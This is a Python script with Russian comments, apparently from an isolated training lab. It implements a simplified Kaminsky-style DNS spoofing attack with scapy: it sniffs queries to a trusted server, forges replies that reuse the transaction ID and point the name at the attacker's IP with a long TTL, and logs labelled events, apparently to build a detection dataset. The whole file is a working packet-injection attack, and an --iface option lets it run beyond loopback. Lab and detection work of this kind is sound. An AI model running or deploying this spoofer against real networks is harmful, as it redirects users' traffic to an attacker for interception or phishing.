# -*- coding: utf-8 -*-
"""
lab_spoofer.py
Имитация подмены DNS-ответа (упрощённая модель атаки Каминского) ДЛЯ
ИЗОЛИРОВАННОГО УЧЕБНОГО СТЕНДА: атакующий компонент работает только на
loopback-интерфейсе (SNIFF_IFACE = "lo"), видит запросы жертвы к
доверенному серверу стенда и "выигрывает гонку", отправляя поддельный
ответ с тем же Transaction ID и тем же именем, но с IP атакующего —
раньше легитимного ответа.

Требует: scapy, dnslib (pip install scapy dnslib), права на raw-сокеты
(root / CAP_NET_RAW) и выполнение строго в закрытой лабораторной сети.

Запуск:
    sudo python3 lab_spoofer.py
"""

import argparse
import platform

from scapy.all import sniff, send, conf, IP, UDP, Raw
from dnslib import DNSRecord, RR, QTYPE, A

from dns_common import (
    TRUSTED_SERVER_IP, TRUSTED_SERVER_PORT, ATTACKER_IP,
    get_loopback_iface, append_jsonl, now,
)

ATTACK_LOG = "logs/attacker_events.jsonl"


SNIFF_IFACE = None  # задаётся в main() из --iface или автоопределения


def handle_packet(pkt):
    if not (pkt.haslayer(IP) and pkt.haslayer(UDP)):
        return
    udp = pkt[UDP]
    # интересуют только запросы, летящие К доверенному серверу стенда
    if udp.dport != TRUSTED_SERVER_PORT:
        return

    try:
        # Scapy разбирает порт 5353 как DNS (mDNS), слоя Raw может не быть,
        # поэтому берём байты всей полезной нагрузки UDP
        query = DNSRecord.parse(bytes(pkt[UDP].payload))
    except Exception:
        return
    if query.header.qr != 0:  # это должен быть запрос, не ответ
        return

    qname = str(query.q.qname)
    txid = query.header.id
    victim_ip = pkt[IP].src
    victim_port = udp.sport

    # --- формируем поддельный ответ: тот же txid, то же имя, IP атакующего ---
    forged = query.reply()
    forged.add_answer(RR(qname, QTYPE.A, rdata=A(ATTACKER_IP), ttl=86400))
    # аномально большой TTL — типичный признак "подброшенной" записи,
    # которую атакующий хочет закрепить в кэше жертвы подольше

    forged_pkt = (
        IP(src=TRUSTED_SERVER_IP, dst=victim_ip)
        / UDP(sport=TRUSTED_SERVER_PORT, dport=victim_port)
        / Raw(load=forged.pack())
    )
    send(forged_pkt, verbose=False)

    append_jsonl(ATTACK_LOG, {
        "ts": now(),
        "domain": qname,
        "query_txid": txid,  # здесь атакующий ЧИТАЕТ настоящий TXID из перехваченного
        "txid": txid,        # запроса, поэтому совпадает намеренно (успешная подмена)
        "query_src_ip": victim_ip,
        "query_src_port": victim_port,
        "resp_src_ip": TRUSTED_SERVER_IP,   # подделан!
        "resp_dst_port": victim_port,
        "rcode": 0,
        "answers": [{"ip": ATTACKER_IP, "ttl": 86400}],
        "server_tag": "attacker",
        "label": 1,
    })
    print(f"[spoofer] {qname} (txid={txid}) -> подменён на {ATTACKER_IP} "
          f"для жертвы {victim_ip}:{victim_port}")


def main():
    global SNIFF_IFACE
    ap = argparse.ArgumentParser()
    ap.add_argument("--iface", default=None,
                     help="имя loopback-интерфейса (если автоопределение не сработало; "
                          "на Windows см. вывод get_if_list() из scapy)")
    args = ap.parse_args()

    SNIFF_IFACE = args.iface or get_loopback_iface()
    if platform.system() == "Linux":
        # обычный L3-сокет Scapy не доставляет пакеты через loopback в Linux
        from scapy.all import L3RawSocket
        conf.L3socket = L3RawSocket
    else:
        conf.iface = SNIFF_IFACE
    print(f"[spoofer] перехват на '{SNIFF_IFACE}', цель udp/{TRUSTED_SERVER_PORT} (ТОЛЬКО ЛАБА)")
    print("[spoofer] на Windows запускайте терминал от имени администратора, "
          "на Linux/macOS — через sudo")
    sniff(iface=SNIFF_IFACE, filter=f"udp port {TRUSTED_SERVER_PORT}",
          prn=handle_packet, store=False)


if __name__ == "__main__":
    main()
